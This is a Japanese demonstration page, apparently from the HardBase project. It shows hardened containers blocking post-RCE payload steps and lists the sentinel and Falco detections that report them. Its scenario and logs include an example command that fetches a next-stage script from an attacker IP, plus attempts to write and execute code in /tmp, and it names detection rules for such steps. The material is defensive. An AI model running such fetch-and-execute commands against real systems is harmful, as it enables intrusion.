# 検知の実証：HardBase コンテナへの RCE

[English](detection-demo.md)

このページでは、**わざと脆弱にした**サービスを HardBase が守る様子を示します。サービス内部で
バッファオーバーフロー / RCE が起きた *後* に攻撃者のペイロードが行うことを再現し、硬化が何を
止め、監視側が何を報告するかを取得します。以下のログはすべて、本リポジトリで実際に取得した
出力です。

> 脆弱なサービスは、このテストのためだけに作った使い捨てのデモです。出荷するイメージには
> **含まれません** — HardBase の製品リポジトリに、意図的なコマンド実行エンドポイントを持つ
> サービスを置くべきではありません。

## シナリオ

攻撃者が Web サービスのメモリ破壊バグを見つけ、RCE に成功したとします。ペイロードは、よくある
侵入後の手口を試します。

1. **次の段階をダウンロードする** — `curl http://203.0.113.7/x.sh`（だめなら `/bin/sh` に切り替え）。
2. **コードをディスクに書いて実行する** — `/app`、`/etc`、そして `/tmp` に `echo` でスクリプトを
   書き、実行する。

サービスは普通の HardBase コンテナとして動きます。`base-static` 上、読み取り専用ルート、
capabilities 全削除、`no-new-privileges`、`/tmp` は `noexec,nosuid,nodev` — フルスタックの
サンプルが使う `x-hardening` プロファイルそのものです。

## 硬化の働き

ペイロードが各手順の結果を報告します。稼働中のコンテナから取得：

```text
[BLOCKED] exec curl http://203.0.113.7/x.sh -> exec: "curl": executable file not found in $PATH
[BLOCKED] exec /bin/sh -c 'id'              -> fork/exec /bin/sh: no such file or directory
[BLOCKED] write code to /app/x.sh           -> open /app/x.sh: read-only file system
[BLOCKED] write code to /etc/x.sh           -> open /etc/x.sh: read-only file system
[RAN]     write code to /tmp/x.sh           -> ok
[BLOCKED] exec /tmp/x.sh                     -> fork/exec /tmp/x.sh: permission denied
```

| 攻撃者の手順 | 結果 | 理由 |
| --- | --- | --- |
| `exec curl …` | 失敗 | イメージに `curl` がない |
| `exec /bin/sh …` | 失敗 | イメージにシェルがない |
| `/app`・`/etc` への書き込み | 失敗 | 読み取り専用ルート |
| `/tmp` への書き込み | **成功** | `/tmp` だけが書き込める（tmpfs） |
| `exec /tmp/x.sh` | 失敗 | `/tmp` は `noexec` でマウント |

攻撃者ができる唯一のこと — `/tmp` へのファイル書き込み — も、どこにもつながりません。そのファイルは
実行できず、コンテナを再起動すれば消えます。次の段階も、シェルも取れず、何も残らず、何も実行
できません。

## 監視側の報告

### sentinel（常時稼働・カーネルサポート不要）

`sentinel` は読み取り専用のソケットプロキシ経由で Docker のイベントストリームを監視します。
HardBase コンテナへの `exec` は `high` で報告されます — コンテナにシェルがなく着地できなくても、
試み自体が記録されます。デモを調査中に取得した実イベント：

```json
{"time":"...","type":"detection.container_exec","severity":"high","source":"docker",
 "rule":"exec-into-container","message":"Unexpected exec into a HardBase container: vuln-demo",
 "container":{"name":"vuln-demo","image":"hardbase/vuln-demo:dev"},"process":{"cmdline":"/bin/sh "}}
{"time":"...","type":"detection.container_exec","severity":"high","source":"docker",
 "rule":"exec-into-container","container":{"name":"vuln-demo"},"process":{"cmdline":"/tmp/x.sh "}}
```

フルスタックのサンプルに対して実際に取得した様子です。運用者がシェル、続いて `curl` を試し、
さらに硬化を外したイメージを起動すると、各試行が `sentinel` のストリームに現れます。

![exec の試行と硬化違反をリアルタイムに報告する sentinel](assets/demo.gif)

HardBase イメージを硬化なしで起動した場合も報告されます：

```json
{"type":"detection.hardening_violation","severity":"high","source":"docker",
 "container":{"name":"demo-violation"},
 "details":{"violations":"rootfs_writable,runs_as_root,no_new_privileges_missing"}}
```

### Falco（任意・コンテナ *内部* の試みを捉える）

上記の手順はサービスプロセスの **内部** で起きるため、Docker のイベントストリームからは見えません。
そこは Falco の担当です。この攻撃に対応するルールは `policy.yaml` から生成され、
[`policies/falco/hardbase_rules.yaml`](../policies/falco/hardbase_rules.yaml) に収録されています。

| 攻撃者の手順 | Falco ルール | 重要度 |
| --- | --- | --- |
| `curl` / `/bin/sh` の `execve` 失敗 | `HardBase Failed Exec` | error |
| `/tmp` からのファイル実行 | `HardBase Fileless Or Tmp Execution` | critical |
| `writable` 以外への書き込み | `HardBase <svc> Unexpected File Write` | error |
| `egress` 以外への通信 | `HardBase <svc> Unexpected Egress` | critical |

これらのルールは Falco の既定ルールセットと一緒に問題なく読み込まれます：

```text
/etc/falco/rules.d/hardbase_rules.yaml | schema validation: ok
/etc/falco/rules.d/hardbase_rules.yaml: Ok, with warnings
```

## テスト環境についての正直な注記

このテストに使ったクラウドコンテナでは、Falco のカーネルプローブを **起動できませんでした**。
modern eBPF エンジンはロックメモリ上限の引き上げを必要としますが、このサンドボックスはそれを
許可しません：

```text
Opening 'syscall' source with modern BPF probe.
[libs]: libpman: unable to bump RLIMIT_MEMLOCK to RLIM_INFINITY (errno: 1 | message: Operation not permitted)
An error occurred in an event source, forcing termination...
Error: unable to configure the libpman state.
```

したがって、この環境では：

- **実機で確認済み：** 上記の硬化の結果と、`sentinel` の `detection.container_exec` および
  `detection.hardening_violation` イベント（これらは Docker のイベントストリーム由来で、eBPF は不要）。
- **ロード検証のみ：** コンテナ内部の `curl`/`sh`/`/tmp` の試みを捉える Falco ルール。構文と読み込みは
  検証済みですが、この攻撃に対する Falco の実アラートを取得するには、eBPF/BTF 対応（カーネル 5.8+）で
  特権コンテナを起動できる通常の Linux ホストが必要です。そこでは
  `docker compose --profile falco up -d` で有効になります。

## 再現方法

eBPF が使える Linux ホストで、`base-static` イメージに同じ `x-hardening` プロファイルを付けた
コマンド実行エンドポイント付きの小さなサービスを用意し、Falco を有効にしてエンドポイントを
叩きます。

```sh
cd examples/full-stack
docker compose --profile falco up -d
# 脆弱なエンドポイントを叩いてから：
docker compose logs sentinel | grep detection   # exec・硬化違反
docker compose logs falco                        # コンテナ内部の exec 失敗 / tmp 実行アラート
```
